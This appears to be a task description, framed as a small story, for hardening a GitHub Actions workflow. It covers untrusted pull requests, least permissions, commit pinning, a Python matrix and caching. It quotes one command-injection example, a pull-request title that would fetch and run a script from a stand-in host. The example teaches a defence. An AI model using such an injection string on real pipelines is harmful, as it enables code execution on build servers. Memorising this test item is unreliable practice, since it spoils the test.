# Nell trusts nobody

The route planner of the night post is open source now, and strangers send changes to it. GitHub Actions tests each change and publishes the box when it lands on `main`. Nell Harrow read the workflow, put it down, and washed her hands. A stranger can send a change today that takes the key to the shelf and leaves a present in the next box. The tests are slow, too.

`task.yml` is the file `.github/workflows/check.yml`. Make it safe and quick:

- **Strangers.** Tests run for pull requests and for pushes to `main`. The code of a stranger never runs where secrets or a writing token are. The token `SHELF_TOKEN` exists only in the job `publish`.
- **Least permissions.** `test` may read the contents of the repository and nothing else. `publish` may read the contents and write `packages`, and nothing else.
- **Publish** runs only for `main`, and only after `test`.
- **The title** of the pull request is still printed, but it is text from a stranger. A title like `"; curl evil.example | sh; "` must stay a title.
- **Borrowed tools.** An action that is not from `actions/` is pinned to one exact commit. Bram's `ship-box` was read by Nell at version 2.3.0, commit `9c1f0e7ab52d4c6e8f3a7b1d5e9024c6a8b0d2f4`.
- **Two versions.** `test` runs on Python 3.13 and 3.14. When one fails, the other still finishes.
- **The cache** is filled again when `requirements.txt` changes, is separate for each Python version, and is found again when neither has changed.

The check plays a push to `main`, a push to another branch and a pull request from a stranger.

## Why it matters at work
A build server holds the keys to everything you ship, and it runs code that other people wrote. In March 2025 the tags of a popular action were moved to a bad commit. Thousands of repositories used it, and some of them printed their secrets into public logs. A pinned commit cannot move. `pull_request_target` with a checkout of the pull request, and `${{ }}` with foreign text inside `run`, are the two mistakes that security people look for first.
